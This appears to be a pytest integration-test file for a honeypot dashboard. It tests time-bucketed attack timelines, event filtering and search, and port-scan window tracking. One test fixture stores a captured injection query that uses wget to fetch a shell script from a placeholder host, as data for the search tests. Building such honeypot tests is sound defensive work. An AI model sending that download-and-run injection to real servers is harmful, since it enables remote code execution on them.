"""リポジトリ（実 PostgreSQL）と IPContextStore（実 Redis）の結合テスト."""

from datetime import UTC, datetime
from uuid import uuid4
from zoneinfo import ZoneInfo

import pytest

from honeywatch.db import session as db_session
from honeywatch.db.models import AttackEventModel
from honeywatch.db.repositories.attack import _MONTH_SENTINEL, AttackEventRepository
from honeywatch.detection import ipcontext
from honeywatch.detection.ipcontext import IPContextStore


def _row(ts: datetime, protocol: str = "ssh", ip: str = "203.0.113.1") -> AttackEventModel:
    return AttackEventModel(
        id=uuid4(),
        timestamp=ts,
        source_ip=ip,
        source_port=1,
        destination_port=22 if protocol == "ssh" else 8080,
        protocol=protocol,
        event_type="ssh_login_attempt" if protocol == "ssh" else "http_request",
        raw_data={},
    )


async def _insert(*rows: AttackEventModel) -> None:
    async for s in db_session.get_session():
        s.add_all(rows)
        await s.commit()


JST = ZoneInfo("Asia/Tokyo")


async def _timeline(
    interval: int,
    until: datetime,
    since: datetime | None = None,
) -> list[tuple[datetime, int]]:
    async for s in db_session.get_session():
        result = await AttackEventRepository(s).get_timeline(
            since=since, until=until, interval_minutes=interval
        )
        return [(r["timestamp"], r["total"]) for r in result]  # type: ignore[misc]
    return []


def _t(h: int, m: int, month: int = 1) -> datetime:
    return datetime(2026, month, 10, h, m, tzinfo=UTC)


async def test_timeline_15_minute_buckets(db: None) -> None:
    """15 分間隔は 00/15/30/45 分の境界で集計する（以前は date_trunc('quarter_hour') でエラー）."""
    await _insert(_row(_t(10, 1)), _row(_t(10, 14)), _row(_t(10, 16)), _row(_t(10, 44)))

    assert await _timeline(15, until=_t(10, 44)) == [
        (_t(10, 0), 2),
        (_t(10, 15), 1),
        (_t(10, 30), 1),
    ]


async def test_timeline_5_minute_buckets(db: None) -> None:
    """5 分間隔は 5 分境界で集計する（以前は 1 分単位になっていた）."""
    await _insert(_row(_t(10, 1)), _row(_t(10, 4)), _row(_t(10, 5)), _row(_t(10, 12)))

    assert await _timeline(5, until=_t(10, 12)) == [(_t(10, 0), 2), (_t(10, 5), 1), (_t(10, 10), 1)]


async def test_timeline_hour_and_month_buckets(db: None) -> None:
    await _insert(_row(_t(10, 1)), _row(_t(10, 59)), _row(_t(11, 0)), _row(_t(9, 0, month=3)))

    hourly = await _timeline(60, until=_t(9, 0, month=3))
    # 攻撃が無かった時間も 0 件として並ぶ（修正 spec 5.03 / T2）
    assert hourly[:3] == [(_t(10, 0), 2), (_t(11, 0), 1), (_t(12, 0), 0)]
    assert hourly[-1] == (_t(9, 0, month=3), 1)
    assert sum(n for _, n in hourly) == 4
    month = await _timeline(_MONTH_SENTINEL, until=_t(9, 0, month=3))
    # 2 月は 0 件として並ぶ
    assert [(ts.astimezone(JST).month, n) for ts, n in month] == [(1, 3), (2, 0), (3, 1)]


async def test_timeline_fills_empty_buckets_between_since_and_until(db: None) -> None:
    """since から until までの全区間を返し、攻撃が無い区間は 0 件にする（T2）."""
    await _insert(_row(_t(10, 20)), _row(_t(10, 25), "http"))

    result = await _timeline(15, since=_t(9, 40), until=_t(10, 50))

    assert result == [
        (_t(9, 30), 0),
        (_t(9, 45), 0),
        (_t(10, 0), 0),
        (_t(10, 15), 2),
        (_t(10, 30), 0),
        (_t(10, 45), 0),
    ]


async def test_timeline_month_boundary_is_japan_time(db: None) -> None:
    """月の区切りは日本時間。3/1 01:00 JST（= 2/28 16:00 UTC）は 3 月に数える（T3）."""
    await _insert(
        _row(datetime(2026, 2, 28, 16, 0, tzinfo=UTC)),  # 3/1 01:00 JST
        _row(datetime(2026, 2, 28, 14, 59, tzinfo=UTC)),  # 2/28 23:59 JST
    )

    month = await _timeline(_MONTH_SENTINEL, until=datetime(2026, 3, 5, tzinfo=UTC))

    assert [(ts.astimezone(JST).month, n) for ts, n in month] == [(2, 1), (3, 1)]
    # 区間の代表時刻は日本時間の月初 00:00
    assert month[1][0] == datetime(2026, 3, 1, tzinfo=JST)


async def test_list_events_filters(db: None) -> None:
    await _insert(
        _row(_t(10, 0), "ssh", "198.51.100.1"),
        _row(_t(10, 5), "http", "198.51.100.1"),
        _row(_t(10, 10), "http", "198.51.100.2"),
    )
    async for s in db_session.get_session():
        repo = AttackEventRepository(s)
        events, total = await repo.list_events(protocol="http", source_ip="198.51.100.1")
        assert total == 1
        assert events[0].protocol == "http"
        _, total_all = await repo.list_events()
        assert total_all == 3


def _raw(
    event_type: str, raw_data: dict[str, object], ts: datetime | None = None
) -> AttackEventModel:
    protocol = event_type.split("_", 1)[0]
    return AttackEventModel(
        id=uuid4(),
        timestamp=ts or _t(9, 0),
        source_ip="203.0.113.50",
        source_port=1,
        destination_port=22 if protocol == "ssh" else 8080,
        protocol=protocol,
        event_type=event_type,
        raw_data=raw_data,
    )


async def _search(**filters: str) -> tuple[list[str], int]:
    async for s in db_session.get_session():
        events, total = await AttackEventRepository(s).list_events(**filters)  # type: ignore[arg-type]
        return [e.event_type for e in events], total
    return [], 0


async def test_list_events_event_type_and_search(db: None) -> None:
    """イベントタイプの絞り込みと、raw_data の部分一致検索（spec 8）."""
    await _insert(
        _raw("ssh_login_attempt", {"username": "root", "password": "123456"}),
        _raw("ssh_connection", {"client_version": "SSH-2.0-Go"}),
        _raw("http_request", {"path": "/shell", "query": "cd+/tmp;WGET+http://x/a.sh"}),
        _raw("http_request", {"path": "/index.php", "body_preview": "a=100%_done"}),
        _raw("http_login_attempt", {"path": "/login", "email": "admin@example.com"}),
    )

    # イベントタイプ
    types, total = await _search(event_type="http_request")
    assert total == 2 and set(types) == {"http_request"}

    # 大文字・小文字を区別しない部分一致（キーではなく値で検索できる）
    _, total = await _search(q="wget")
    assert total == 1
    _, total = await _search(q="ADMIN@EXAMPLE")
    assert total == 1
    _, total = await _search(q="ssh-2.0-go")
    assert total == 1

    # % と _ は文字どおり（ワイルドカードにならない）
    _, total = await _search(q="100%_done")
    assert total == 1
    _, total = await _search(q="%")
    assert total == 1
    _, total = await _search(q="_")
    assert total == 1

    # キー名には当たらない。入れ子（headers）の値と数値（status_code）には当たる
    _, total = await _search(q="body_preview")
    assert total == 0
    await _insert(
        _raw(
            "http_request",
            {"path": "/", "headers": {"User-Agent": "Nikto/2.5"}, "status_code": 418},
        )
    )
    _, total = await _search(q="nikto")
    assert total == 1
    _, total = await _search(q="418")
    assert total == 1

    # 組み合わせ・該当なし
    _, total = await _search(event_type="ssh_connection", q="wget")
    assert total == 0
    _, total = await _search(protocol="http", q="/login")
    assert total == 1


@pytest.fixture
def clock(monkeypatch: pytest.MonkeyPatch) -> list[float]:
    now = [1_000_000.0]
    monkeypatch.setattr(ipcontext.time, "time", lambda: now[0])
    return now


async def test_ipcontext_port_scan_window(redis_clean: str, clock: list[float]) -> None:
    """接続ポートは port_scan の時間窓内のものだけ数える（以前は窓が効いていなかった）."""
    store = IPContextStore(redis_url=redis_clean)
    ip = "192.0.2.77"

    await store.update_and_get(ip, 22, time_window=600, port_time_window=300)
    clock[0] += 100
    await store.update_and_get(ip, 8080, time_window=600, port_time_window=300)
    clock[0] += 250  # 22 は 350 秒前 → 窓外
    ctx = await store.update_and_get(ip, 80, time_window=600, port_time_window=300)

    assert ctx.distinct_ports == {8080, 80}
    assert ctx.recent_attempts == 3  # 試行回数の窓（600 秒）はそのまま
    await store.close()


async def test_ipcontext_same_port_refreshes_timestamp(
    redis_clean: str, clock: list[float]
) -> None:
    store = IPContextStore(redis_url=redis_clean)
    ip = "192.0.2.78"
    await store.update_and_get(ip, 22, port_time_window=300)
    clock[0] += 200
    await store.update_and_get(ip, 22, port_time_window=300)  # 最終接続時刻を更新
    clock[0] += 200
    ctx = await store.update_and_get(ip, 8080, port_time_window=300)

    assert ctx.distinct_ports == {22, 8080}
    await store.close()
